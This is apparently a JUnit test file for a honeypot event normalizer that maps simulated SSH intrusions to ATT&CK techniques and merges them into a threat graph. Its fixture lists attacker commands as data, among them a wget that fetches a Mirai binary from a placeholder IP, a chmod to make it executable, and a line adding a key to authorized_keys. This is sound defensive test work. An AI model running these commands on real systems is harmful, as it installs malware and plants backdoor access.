package com.tkrcet.honeygraph;

import com.tkrcet.honeygraph.ingest.EventNormalizer;
import com.tkrcet.honeygraph.ingest.TechniqueCatalog;
import com.tkrcet.honeygraph.model.AttackSession;
import com.tkrcet.honeygraph.model.EdgeType;
import com.tkrcet.honeygraph.model.HoneypotSensor;
import com.tkrcet.honeygraph.model.KillChainStage;
import com.tkrcet.honeygraph.model.NodeType;
import com.tkrcet.honeygraph.model.RawEvent;
import com.tkrcet.honeygraph.model.Severity;
import com.tkrcet.honeygraph.store.GraphRepository;
import com.tkrcet.honeygraph.store.GraphUpdate;
import org.junit.jupiter.api.Test;

import java.util.List;

import static org.assertj.core.api.Assertions.assertThat;

class EventNormalizerTest {

    private final EventNormalizer normalizer = new EventNormalizer(new TechniqueCatalog(),
            new com.tkrcet.honeygraph.security.CredentialProtector("test"));
    private final HoneypotSensor sensor = new HoneypotSensor("hp-test", "Test", "cowrie", "Lab", "IN", 0, 0, List.of("SSH"));

    private RawEvent compromise(String ip) {
        RawEvent e = new RawEvent();
        e.setSensorId("hp-test");
        e.setSrcIp(ip);
        e.setDstPort(22);
        e.setProtocol("ssh");
        e.setCountryCode("NL");
        e.setLogins(List.of(new RawEvent.Login("root", "admin", false), new RawEvent.Login("root", "1234", true)));
        e.setCommands(List.of("uname -a", "wget http://198.51.100.9/bins/mirai.arm7", "chmod +x mirai.arm7",
                "echo key >> ~/.ssh/authorized_keys"));
        e.setDownloads(List.of(new RawEvent.Download("http://198.51.100.9/bins/mirai.arm7", "ABC123", null, 100L)));
        return e;
    }

    @Test
    void mapsBehaviourToAttackTechniquesAndKillChain() {
        AttackSession s = normalizer.normalize(compromise("203.0.113.5"));
        assertThat(s.getService()).isEqualTo("SSH");
        assertThat(s.getTechniques()).contains("T1110.004", "T1078", "T1082", "T1105", "T1222.002", "T1098.004");
        assertThat(s.getStages()).contains(KillChainStage.DELIVERY, KillChainStage.EXPLOITATION, KillChainStage.INSTALLATION);
        assertThat(s.getSeverity()).isEqualTo(Severity.CRITICAL);
    }

    @Test
    void identicalEntitiesAreMergedIntoTheGlobalGraph() {
        GraphRepository graph = new GraphRepository();
        for (String ip : List.of("203.0.113.5", "203.0.113.6", "203.0.113.5")) {
            RawEvent e = compromise(ip);
            AttackSession s = normalizer.normalize(e);
            GraphUpdate u = normalizer.decompose(s, e, sensor);
            graph.merge(u);
        }
        assertThat(graph.nodes(NodeType.IP)).hasSize(2);
        assertThat(graph.nodes(NodeType.MALWARE)).hasSize(1);
        String malware = NodeType.MALWARE.id("abc123");
        assertThat(graph.node(malware).orElseThrow().getProps().get("family")).isEqualTo("Mirai");
        assertThat(graph.edgesOf(malware).stream().filter(e -> e.getType() == EdgeType.DOWNLOADED)).hasSize(2);
        assertThat(graph.edgesOf(NodeType.IP.id("203.0.113.5")).stream()
                .filter(e -> e.getType() == EdgeType.ATTACKED).findFirst().orElseThrow().getCount()).isEqualTo(2);
        assertThat(graph.sessionCount()).isEqualTo(3);
    }

    @Test
    void namedFamiliesWinOverArchitectureSuffix() {
        assertThat(EventNormalizer.family("gafgyt.x86")).isEqualTo("Gafgyt");
        assertThat(EventNormalizer.family("bot.mips")).isEqualTo("Mirai");
        assertThat(EventNormalizer.family("kdevtmpfsi")).isEqualTo("CoinMiner");
    }
}
